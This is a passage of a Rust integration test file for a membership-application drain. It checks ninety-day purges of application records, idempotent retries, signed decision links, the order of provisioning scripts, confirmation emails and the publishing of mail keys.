    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!path.exists(), "the abandoned record was not purged");
    assert!(
        undated_path.exists(),
        "the undated record was purged on a guess"
    );
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "the username is released: {}",
        fix.scripts_log()
    );
    let line = format!("\"intent\":\"purge-{TOKEN}\"");
    assert_eq!(fix.journal().matches(&line).count(), 2, "{}", fix.journal());
    assert!(
        !fix.journal()
            .contains(&format!("\"intent\":\"purge-{OTHER_TOKEN}\"")),
        "{}",
        fix.journal()
    );

    // A retry adds no line and runs no second release.
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.scripts_log()
            .matches("delete-user.sh secretary")
            .count(),
        1,
        "{}",
        fix.scripts_log()
    );
    assert_eq!(fix.journal().matches(&line).count(), 2, "{}", fix.journal());
}

/// A declined purge interrupted between its two removals must keep the
/// application file, the name the next pass enumerates, until the answers in
/// `reviewed/` are gone. The retry finishes without releasing the username a
/// second time.
#[test]
fn a_declined_purge_keeps_the_application_until_the_reviewed_copy_is_gone() {
    let fix = Fix::new("purge-decline-anchor");
    let mut record = fix.filed(
        "secretary",
        "cash",
        &[("rail", "cash"), ("cannot_pay", "I have no money")],
    );
    record["stage"] = json!("declined: no reason given");
    record["decided_at"] = json!(kyriakon_control_core::util::after_days(-8));
    record["filed_at"] = json!(kyriakon_control_core::util::after_days(-100));
    fix.rewrite_record(&record);
    let application = fix.dir.join(format!("store/applications/{TOKEN}.json"));
    let reviewed = fix.dir.join(format!("store/reviewed/{TOKEN}.json"));
    std::fs::create_dir_all(reviewed.parent().unwrap()).unwrap();
    // A directory at the snapshot's name fails the unlink after the journal
    // line and the release, as an interrupted second removal would.
    std::fs::create_dir(&reviewed).unwrap();

    let out = fix.drain();
    assert!(
        !out.status.success(),
        "the interrupted pass reported success"
    );
    assert!(
        application.exists(),
        "the application file went before the reviewed copy was gone"
    );
    assert_eq!(
        fix.scripts_log()
            .matches("delete-user.sh secretary")
            .count(),
        1,
        "{}",
        fix.scripts_log()
    );

    std::fs::remove_dir(&reviewed).unwrap();
    std::fs::write(&reviewed, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!reviewed.exists(), "the answers were left in reviewed/");
    assert!(
        !application.exists(),
        "the application file was left behind"
    );
    assert_eq!(
        fix.scripts_log()
            .matches("delete-user.sh secretary")
            .count(),
        1,
        "the retry released the username a second time: {}",
        fix.scripts_log()
    );
    let line = format!("\"intent\":\"purge-{TOKEN}\"");
    assert_eq!(fix.journal().matches(&line).count(), 2, "{}", fix.journal());
}

/// The same anchor for an abandoned application: the token record stays until
/// the reviewed copy is gone, and the retry releases the name once.
#[test]
fn an_abandoned_purge_keeps_the_application_until_the_reviewed_copy_is_gone() {
    let fix = Fix::new("purge-abandoned-anchor");
    let record = fix.filed_with("secretary", "cash", &[("rail", "cash")], None, None);
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    let application = fix.dir.join(format!("store/applications/{TOKEN}.json"));
    let reviewed = fix.dir.join(format!("store/reviewed/{TOKEN}.json"));
    std::fs::create_dir_all(reviewed.parent().unwrap()).unwrap();
    std::fs::create_dir(&reviewed).unwrap();

    let out = fix.drain();
    assert!(
        !out.status.success(),
        "the interrupted pass reported success"
    );
    assert!(
        application.exists(),
        "the abandoned record went before the reviewed copy was gone"
    );
    assert_eq!(
        fix.scripts_log()
            .matches("delete-user.sh secretary")
            .count(),
        1,
        "{}",
        fix.scripts_log()
    );

    std::fs::remove_dir(&reviewed).unwrap();
    std::fs::write(&reviewed, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!reviewed.exists(), "the answers were left in reviewed/");
    assert!(
        !application.exists(),
        "the abandoned record was left behind"
    );
    assert_eq!(
        fix.scripts_log()
            .matches("delete-user.sh secretary")
            .count(),
        1,
        "the retry released the username a second time: {}",
        fix.scripts_log()
    );
}

/// An earlier release can leave a reviewed snapshot with no application file:
/// the pass journalled and removed the record, then failed on the review copy.
/// The next pass must finish it, but a snapshot whose payment window is still
/// open is the card join, not garbage: it keeps the join and loses only the
/// answers, and a payment through the link still credits the account.
#[test]
fn an_orphaned_reviewed_snapshot_keeps_a_live_payment_join() {
    let fix = Fix::new("purge-review-orphan-window");
    let record = fix.filed(
        "secretary",
        "card",
        &[("rail", "card"), ("cannot_pay", "I have no money")],
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let token_ref = fix.account("secretary")["payment"]["token_ref"]
        .as_str()
        .expect("a paid approval draws a token")
        .to_string();
    age_filed_at(&fix, &format!("reviewed/{TOKEN}.json"), 100);
    // The earlier pass removed the application and its mailbox copy, and left
    // the root snapshot: the post-first-unlink state with an open window.
    std::fs::remove_file(fix.dir.join(format!("store/applications/{TOKEN}.json"))).unwrap();
    std::fs::remove_file(fix.dir.join("store/accounts/secretary/application.json")).unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let snapshot = fix.read(&format!("reviewed/{TOKEN}.json"));
    assert!(
        snapshot.contains(&token_ref),
        "the live payment join went with the snapshot: {snapshot}"
    );
    assert!(
        !snapshot.contains("cannot_pay") && !snapshot.contains("I have no money"),
        "the answers survived the ninety days: {snapshot}"
    );

    fix.stripe_session_repair(TOKEN);
    fix.webhook("evt_orphan_paid", "invoice.paid", invoice("in_orphan_paid"));
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.account("secretary")["payment"]["paid_until"].is_string(),
        "the payment after the purge pass did not credit the account"
    );
    assert_eq!(payment_lines(&fix).len(), 1, "{:?}", payment_lines(&fix));
}

/// A reviewed snapshot an earlier release left behind has no application file
/// to enumerate it. Once ADR 0005's ninety days are up it goes, without
/// releasing a name; a younger snapshot and a file whose name is not the token
/// stay, so the sweep is not a bulk delete of `reviewed/`.
#[test]
fn a_reviewed_snapshot_with_no_application_file_purges_after_ninety_days() {
    let fix = Fix::new("purge-review-orphan");
    let mut record = fix.filed(
        "secretary",
        "cash",
        &[("rail", "cash"), ("cannot_pay", "I have no money")],
    );
    record["stage"] = json!("declined: no reason given");
    record["decided_at"] = json!(kyriakon_control_core::util::after_days(-8));
    record["filed_at"] = json!(kyriakon_control_core::util::after_days(-100));
    fix.rewrite_record(&record);
    let reviewed_dir = fix.dir.join("store/reviewed");
    std::fs::create_dir_all(&reviewed_dir).unwrap();
    let reviewed = reviewed_dir.join(format!("{TOKEN}.json"));
    std::fs::write(&reviewed, serde_json::to_vec_pretty(&record).unwrap()).unwrap();

    let mut young = record.clone();
    young["status_token"] = json!(OTHER_TOKEN);
    young["filed_at"] = json!(kyriakon_control_core::util::after_days(-10));
    let young_path = reviewed_dir.join(format!("{OTHER_TOKEN}.json"));
    std::fs::write(&young_path, serde_json::to_vec_pretty(&young).unwrap()).unwrap();

    // A file the sweep cannot prove is a snapshot of this token: its name is
    // not a status token.
    let planted = reviewed_dir.join("evil.json");
    std::fs::write(&planted, serde_json::to_vec_pretty(&record).unwrap()).unwrap();

    // The post-first-unlink state: the application file an earlier pass
    // enumerated has gone.
    std::fs::remove_file(fix.dir.join(format!("store/applications/{TOKEN}.json"))).unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!reviewed.exists(), "the orphaned snapshot kept the answers");
    assert!(
        young_path.exists(),
        "a snapshot inside the ninety days was swept"
    );
    assert!(
        planted.exists(),
        "a file whose name is not a status token was swept"
    );
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "an orphaned snapshot released a name: {}",
        fix.scripts_log()
    );
}

/// A decided application whose mailbox copy is gone (the account was deleted
/// before the window) is purged from the token directory too, without releasing
/// its name: a release is the abandoned record's. A decided record inside the
/// window stays.
#[test]
fn a_decided_application_with_no_mailbox_copy_purges_after_ninety_days() {
    let fix = Fix::new("purge-decided");
    approved_paid(&fix, "secretary", "cash");
    // The account goes before the window, leaving the token record with no
    // mailbox copy to reach it.
    std::fs::remove_dir_all(fix.dir.join("store/accounts/secretary")).unwrap();
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    close_payment_window(&fix, &format!("applications/{TOKEN}.json"));

    // A decided record inside the window, for a name no account holds. Written
    // directly: `Fix::filed` also writes the fixture to `applications/<TOKEN>`,
    // which would replace the aged record above.
    let young = json!({
        "username": "almoner",
        "status_token": OTHER_TOKEN,
        "filed_at": kyriakon_control_core::util::after_days(-10),
        "front_end": "web",
        "stage": "decided: an account without charge",
        "decided_at": kyriakon_control_core::util::after_days(-10),
        "answers": {},
        "mail_keys": [],
        "rail": "no_charge",
        "no_charge": true,
        "acceptances": [],
        "question_list": "2026-08-01 abc1234",
    });
    std::fs::write(
        fix.dir
            .join(format!("store/applications/{OTHER_TOKEN}.json")),
        serde_json::to_vec_pretty(&young).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "the decided record with no mailbox copy was not purged"
    );
    assert!(
        fix.dir
            .join(format!("store/applications/{OTHER_TOKEN}.json"))
            .exists(),
        "a decided record inside the window was purged"
    );
    let line = format!("\"intent\":\"purge-{TOKEN}\"");
    assert_eq!(fix.journal().matches(&line).count(), 2, "{}", fix.journal());
    assert!(
        !fix.scripts_log().contains("delete-user.sh secretary"),
        "a decided record's name was released: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.journal()
            .contains(&format!("\"intent\":\"purge-{OTHER_TOKEN}\"")),
        "{}",
        fix.journal()
    );
}

/// An approval writes `mark_decided` last, so a failed pass leaves the record at
/// `received` with its intent still queued. The purge must leave it alone and
/// let the retry finish, and take it once the intent is gone.
#[test]
fn a_received_application_with_a_queued_decision_is_kept() {
    let fix = Fix::new("purge-queued");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    // The approval fails at provisioning, so its intent backs off in place and
    // the record is still `received`.
    fix.provision_fails();
    let intent = fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    assert!(
        fix.intents().contains(&format!("{intent}.json")),
        "{:?}",
        fix.intents()
    );

    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "the record was purged from under a queued approval"
    );
    assert!(
        !fix.journal()
            .contains(&format!("\"intent\":\"purge-{TOKEN}\"")),
        "{}",
        fix.journal()
    );

    // The intent gone, the abandoned record purges.
    std::fs::remove_file(fix.dir.join("store/intents").join(format!("{intent}.json"))).unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "the abandoned record was kept after its intent went"
    );
}

/// `kyriakon-admin show` still reports an account once the ninety-day sweep has
/// taken its application record: the application is optional, the state and
/// payment are not.
#[test]
fn show_reports_an_account_whose_application_was_purged() {
    let fix = Fix::new("show-purged");
    let token_ref = approved_paid(&fix, "secretary", "cash");
    age_filed_at(&fix, "accounts/secretary/application.json", 100);
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    close_payment_window(&fix, "accounts/secretary/application.json");
    close_payment_window(&fix, &format!("applications/{TOKEN}.json"));
    assert!(fix.drain().status.success());
    assert!(!fix
        .dir
        .join(format!("store/applications/{TOKEN}.json"))
        .exists());

    let out = fix.ctl(&["show", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    let text = body(&out);
    assert!(text.contains("application secretary purged"), "{text}");
    assert!(text.contains("account secretary"), "{text}");
    assert!(text.contains("state    active"), "{text}");
    assert!(text.contains(&token_ref), "{text}");
}

/// A group's application copy is written into every mailbox. The purge clears
/// all of them and the shared token record, journaling the token once, and
/// leaves the group and mailbox records alone.
#[test]
fn a_groups_application_copy_in_every_mailbox_purges_once() {
    let fix = Fix::new("purge-group");
    let mut record = fix.filed_body("warden");
    record["answers"]["body_addresses"] = json!("secretary: own\nrector: own");
    record["answers"]["body_account_names"] = json!("parish-secretary\nparish-office");
    // Each mailbox needs its own key before an approval will start, and the
    // record on disk is the one an approval reads: `filed_body` has already
    // written it, so the mutation is written back too.
    record["mail_keys"] = json!([
        {
            "mailbox": "parish-secretary",
            "fingerprint": "1111 2222 3333 4444",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nxx\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works",
        },
        {
            "mailbox": "parish-office",
            "fingerprint": "5555 6666 7777 8888",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nxx\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works",
        },
    ]);
    fix.rewrite_record(&record);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "warden");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    for mailbox in ["parish-secretary", "parish-office"] {
        let copy = format!("accounts/{mailbox}/application.json");
        assert!(
            fix.dir.join("store").join(&copy).exists(),
            "{mailbox} has no copy"
        );
        age_filed_at(&fix, &copy, 100);
        close_payment_window(&fix, &copy);
    }
    close_payment_window(&fix, &format!("applications/{TOKEN}.json"));
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    for mailbox in ["parish-secretary", "parish-office"] {
        assert!(
            !fix.dir
                .join("store")
                .join(format!("accounts/{mailbox}/application.json"))
                .exists(),
            "{mailbox}'s copy survived the purge"
        );
        assert!(
            fix.dir
                .join("store")
                .join(format!("accounts/{mailbox}/account.json"))
                .exists(),
            "{mailbox}'s account was touched"
        );
    }
    assert!(!fix
        .dir
        .join(format!("store/applications/{TOKEN}.json"))
        .exists());
    assert!(fix
        .dir
        .join("store/groups/parish.example/group.json")
        .exists());
    assert_eq!(
        fix.journal()
            .matches(&format!("\"intent\":\"purge-{TOKEN}\""))
            .count(),
        2,
        "{}",
        fix.journal()
    );
}

/// Running the drain twice over one `intents/` directory leaves the same store
/// and sends no notice twice. The second pass is made to re-read the same intent,
/// the state a run that died before it deleted the file leaves, so the pass
/// reaches the dedup rather than merely seeing an empty directory.
#[test]
fn two_runs_over_one_intent_directory_send_nothing_twice() {
    let fix = Fix::new("twice");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    let id = fix.file_application(&record);
    let intent = fix.read(&format!("intents/{id}.json"));

    assert!(fix.drain().status.success());
    let after_first = fix.snapshot();
    assert_eq!(
        fix.sent().matches("Subject:").count(),
        1,
        "one review email"
    );

    // The same intent again, as a crash before the delete leaves it: the second
    // pass re-reads it and must find the application already reviewed.
    std::fs::write(
        fix.dir.join("store/intents").join(format!("{id}.json")),
        &intent,
    )
    .unwrap();
    assert!(fix.drain().status.success());
    let after_second = fix.snapshot();

    assert_eq!(
        after_first, after_second,
        "the second run changed the store"
    );
    assert_eq!(
        fix.sent().matches("Subject:").count(),
        1,
        "no second review email"
    );
    assert!(
        fix.intents().is_empty(),
        "the re-read intent is consumed: {:?}",
        fix.intents()
    );
}

/// A kind this build does not implement is refused by name and left in place,
/// and two runs record the refusal once.
#[test]
fn an_unimplemented_kind_is_left_in_place_and_refused_once() {
    let fix = Fix::new("unknown");
    let id = ulid();
    fix.write_intent(
        &id,
        &json!({
            "id": id,
            "kind": "future-kind",
            "filed_at": "2026-10-02T09:00:00Z",
            "application": {"username": "secretary", "status_token": TOKEN},
        }),
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    // Left in place, the second run sees it again.
    assert_eq!(fix.intents(), vec![format!("{id}.json")]);
    assert!(fix.journal().contains("refused"), "{}", fix.journal());
    assert!(fix.journal().contains("future-kind"), "{}", fix.journal());

    assert!(fix.drain().status.success());
    assert_eq!(fix.intents(), vec![format!("{id}.json")]);
    // The refusal is recorded once, not once per run.
    assert_eq!(
        fix.journal().matches("refused").count(),
        1,
        "{}",
        fix.journal()
    );
}

/// A link the review email carried is the one the drain accepts, and a tampered
/// signature changes nothing: the click is verified against the same key, and
/// the application is decided only when it verifies.
#[test]
fn a_signed_link_decides_and_a_tampered_one_does_not() {
    let fix = Fix::new("signature");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());

    // Pull the approve link out of the message the drain just sent.
    let sent = fix.sent();
    let marker = format!("/decide/{TOKEN}?action=approve&sig=");
    let start = sent.find(&marker).expect(&sent) + marker.len();
    let sig: String = sent[start..]
        .chars()
        .take_while(|c| c.is_ascii_hexdigit())
        .collect();
    assert_eq!(sig.len(), 64, "{sig}");

    // A tampered signature is refused and the application is untouched.
    let tampered = format!("{}0", &sig[..63]);
    let id = ulid();
    fix.write_intent(
        &id,
        &json!({
            "id": id, "kind": "approve", "filed_at": "2026-10-02T09:00:00Z",
            "application": {"username": "secretary", "status_token": TOKEN},
            "action": "approve", "sig": tampered,
        }),
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "a tampered signature must not decide the application"
    );
    std::fs::remove_file(fix.dir.join("store/intents").join(format!("{id}.json"))).unwrap();

    // The signature the email actually carried is accepted.
    let id = ulid();
    fix.write_intent(
        &id,
        &json!({
            "id": id, "kind": "approve", "filed_at": "2026-10-02T09:00:00Z",
            "application": {"username": "secretary", "status_token": TOKEN},
            "action": "approve", "sig": sig,
        }),
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
}

/// The approval runs the two provisioning scripts in the order the spec fixes.
#[test]
fn an_approval_provisions_with_add_user_first() {
    let fix = Fix::new("provision");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());

    let log = fix.scripts_log();
    let add = log.find("add-user.sh secretary").expect(&log);
    let member = log.find("provision-member.sh secretary").expect(&log);
    assert!(add < member, "add-user.sh comes first: {log}");
    // The lanes wrote the member's daemon files, so the web index and reload
    // pass runs for a hosting member.
    assert!(
        log.contains("cron-apply.sh --web"),
        "the web index and reload should run: {log}"
    );
    // The account holds its own copy of the application and its notices.
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    assert!(fix
        .dir
        .join("store/accounts/secretary/application.json")
        .exists());
    // The directory is readable by the handler: 0750 with the parent's group,
    // not the 0700 a plain ensure_dir leaves, because the page runs as another
    // account and a directory it cannot enter reads as a missing record.
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(fix.dir.join("store/accounts/secretary"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o750, "the account directory is group-readable");
        // The chown branch only runs as root; where it ran, the handler's group
        // is the parent's, which is what makes 0750 readable to it.
        if unsafe { libc::geteuid() } == 0 {
            use std::os::unix::fs::MetadataExt;
            let dir = std::fs::metadata(fix.dir.join("store/accounts/secretary")).unwrap();
            let parent = std::fs::metadata(fix.dir.join("store/accounts")).unwrap();
            assert_eq!(dir.gid(), parent.gid(), "the parent's group owns it");
        }
    }
    assert!(!fix.read("accounts/secretary/notices.jsonl").is_empty());
    // The completion line is written, so a finished approval does not read like
    // one that died midway.
    assert!(fix.journal().contains("\"applied\""), "{}", fix.journal());
}

/// The confirmation reaches the enqueuer before add-user.sh runs: the envelope
/// is the record of what was agreed, and it must exist before the service does.
#[test]
fn the_confirmation_leaves_before_add_user() {
    let fix = Fix::new("confirmation-order");
    add_user_asks_whether_the_confirmation_left(&fix);
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let log = fix.scripts_log();
    assert!(
        log.contains("confirmation-seen"),
        "add-user.sh ran before the confirmation left: {log}"
    );
    assert!(!log.contains("confirmation-missing"), "{log}");
}

/// A retry after a failed provisioning sends no second confirmation: the stamp
/// is written before the enqueue, so a crash costs an email rather than a
/// duplicate.
#[test]
fn a_retried_approval_sends_no_second_confirmation() {
    let fix = Fix::new("confirmation-retry");
    fix.provision_fails();
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.sent().matches("was confirmed").count(),
        1,
        "the first run sends one: {}",
        fix.sent()
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());

    // The builder works on the retry, as in `a_retried_approval_completes`.
    fix.age_failures();
    fix.provision_requires_key();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    assert_eq!(
        fix.sent().matches("was confirmed").count(),
        1,
        "the retry sends no second confirmation: {}",
        fix.sent()
    );
}

/// A confirmation the enqueuer refuses is not recorded as sent: the approval
/// stops before provisioning, the stamp goes back, and the retry sends it. A
/// stamp left behind would provision the applicant with the letter lost.
#[test]
fn a_confirmation_that_cannot_be_sent_is_not_recorded_as_sent() {
    let fix = Fix::new("confirmation-send-fails");
    let sent = fix.path("sent");
    fix.script(
        "enqueuer.sh",
        &format!(
            "#!/bin/sh\nmsg=$(cat)\ncase \"$msg\" in\n*'cancellation period ends'*) echo 'the mail path is broken' >&2; exit 1;;\nesac\nprintf '%s' \"$msg\" >> '{sent}'\n"
        ),
    );
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());

    // No account was made, and the application does not claim the letter left.
    assert!(
        !fix.dir
            .join("store/accounts/secretary/account.json")
            .exists(),
        "an approval whose confirmation failed must not provision"
    );
    let app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(app.get("confirmation_at").is_none(), "{app}");
    assert!(!fix.sent().contains("was confirmed"), "{}", fix.sent());

    // With the mail path back, the retry sends the confirmation once and goes on.
    fix.enqueuer_works();
    fix.age_failures();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(
        fix.sent().matches("was confirmed").count(),
        1,
        "{}",
        fix.sent()
    );
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
}

/// With no outside address the confirmation travels inside the approval mail,
/// so a failed approval enqueue must not leave that notice recorded as sent: the
/// retry would read it as delivered and the confirmation would be lost. The
/// failed line comes back, and the retry sends the approval once with the
/// confirmation in it.
#[test]
fn a_no_address_confirmation_that_cannot_be_sent_is_resent_on_the_retry() {
    let fix = Fix::new("confirmation-none-send-fails");
    let sent = fix.path("sent");
    fix.script(
        "enqueuer.sh",
        &format!(
            "#!/bin/sh\nmsg=$(cat)\ncase \"$msg\" in\n*'has been approved'*) echo 'the mail path is broken' >&2; exit 1;;\nesac\nprintf '%s' \"$msg\" >> '{sent}'\n"
        ),
    );
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());

    // Provisioning happened, but no notice claims the approval mail left.
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    assert!(
        !fix.read("accounts/secretary/notices.jsonl")
            .contains("approval.paid"),
        "{}",
        fix.read("accounts/secretary/notices.jsonl")
    );
    assert!(!fix.sent().contains("was approved"), "{}", fix.sent());

    // With the mail path back, the retry sends the approval once, and the
    // confirmation is in it.
    fix.enqueuer_works();
    fix.age_failures();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let sent = fix.sent();
    assert_eq!(sent.matches("was approved").count(), 1, "{sent}");
    assert!(sent.contains("digital content"), "{sent}");
    assert!(sent.contains("fourteen days"), "{sent}");
    assert!(
        sent.contains("I give notice that I cancel my contract"),
        "{sent}"
    );
    assert_eq!(
        fix.sent().matches("was confirmed").count(),
        0,
        "the confirmation travels in the approval mail: {sent}"
    );
    assert!(
        fix.read("accounts/secretary/notices.jsonl")
            .contains("approval.paid"),
        "{}",
        fix.read("accounts/secretary/notices.jsonl")
    );
    assert!(fix
        .read(&format!("applications/{TOKEN}.json"))
        .contains("approved: an account was made"));
}

/// The upload key the application carried is written where `provision-member.sh`
/// reads it before that script runs, so an approval completes against the real
/// script's contract rather than only against a stub that ignores the key.
#[test]
fn an_approval_writes_the_upload_key_the_builder_reads() {
    let fix = Fix::new("keyfile");
    fix.provision_requires_key();
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        String::from_utf8_lossy(&out.stderr).is_empty(),
        "the approval reported an error: {}",
        body(&out)
    );
    let key = fix.read("keys/secretary.pub");
    assert!(key.contains(UPLOAD_KEY), "{key}");
    assert!(
        fix.scripts_log().contains("provision-member.sh secretary"),
        "{}",
        fix.scripts_log()
    );
    assert!(fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    // provision-member.sh wrote both lanes, so the record says both are on and
    // the page does not show a member's working site as off.
    let account = stored_account(&fix, "secretary");
    assert_eq!(account.site_served, Some(true));
    assert_eq!(account.capsule_served, Some(true));
}

/// The space-used sweep reads the quota report once and records it on the
/// account, which is the figure the account page shows against the 5 GB. The
/// second pass inside the hour reads nothing, so the report is cached.
#[test]
fn the_drain_records_space_used_from_the_quota_report() {
    let fix = Fix::new("quota-sweep");
    let record = fix.filed("secretary", "no_charge", &[("rail", "no_charge")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    fix.repquota(Some(
        "printf 'User used soft hard grace used soft hard grace\n\
         secretary -- 4096 5242880 5767168 -- 10 0 0\n'",
    ));
    // The filing pass had no account yet, so it wrote no hour stamp. Remove one
    // if a later pass left it, so this pass reads the report afresh.
    let _ = std::fs::remove_file(fix.path("store/quota-check.json"));
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        String::from_utf8_lossy(&out.stderr).is_empty(),
        "the sweep reported an error: {}",
        body(&out)
    );
    let account = stored_account(&fix, "secretary");
    assert_eq!(
        account.space_used,
        Some(4096 * 1024),
        "the used blocks are recorded in bytes"
    );
}

/// An approval publishes the member's mail key into the box keyring the
/// encrypting LMTP reads, named for the localpart and at the mode deploy-mail
/// installs the tracked keys with, before anything can deliver.
#[test]
fn an_approval_publishes_the_mail_key_to_the_keyring() {
    let fix = Fix::new("keyring");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let path = fix.dir.join("keyring/secretary.asc");
    let published = std::fs::read_to_string(&path).expect("the key is in the keyring");
    assert!(
        published.contains("BEGIN PGP PUBLIC KEY BLOCK"),
        "{published}"
    );
    assert_eq!(
        std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o644,
        "the keyring file carries the mode deploy-mail installs"
    );
}

/// An approval offers the member's mail key to the published set through the
/// script the box owns, after the keyring entry and after the member is built:
/// the keyring is what delivers, so nothing about the publish comes before
/// either, and the forge is never on a path the member waits on.
#[test]
fn an_approval_offers_the_mail_key_for_publication() {
    let fix = Fix::new("publish");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let log = fix.scripts_log();
    let offered = log
        .lines()
        .find(|l| l.starts_with("publish-mail-key.sh "))
        .unwrap_or_else(|| panic!("the mail key was not offered to the published set: {log}"));
    assert_eq!(
        offered,
        format!(
            "publish-mail-key.sh secretary {} {}",
            fix.path("keyring/secretary.asc"),
            fix.path("keyring-token"),
        ),
        "the member, the key file and the token are what the script is handed"
    );
    let member = log.find("provision-member.sh secretary").expect(&log);
    let published = log.find("publish-mail-key.sh").expect(&log);
    assert!(
        member < published,
        "the member is built before the publish: {log}"
    );
}

/// A publish that fails is reported with the member and the key, holds the
/// approval back from its record and its notice rather than from mail, and is
/// retried without touching the keyring file: the seven days the drift check
/// allows an unpublished key are the age of that file, so a retry that rewrote
/// it would restart the window forever.
#[test]
fn a_failed_publish_is_reported_and_retried_without_touching_the_key() {
    let fix = Fix::new("publish-fails");
    fix.publish_fails();
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    // The failure is mailed, not printed, and the mail names the member and the
    // key: the drain's alert is where a failure report goes now.
    let sent = fix.sent();
    assert!(sent.contains("publish-mail-key.sh"), "{sent}");
    assert!(
        sent.contains("secretary"),
        "the failure names the member: {sent}"
    );
    assert!(
        sent.contains("1111 2222 3333 4444"),
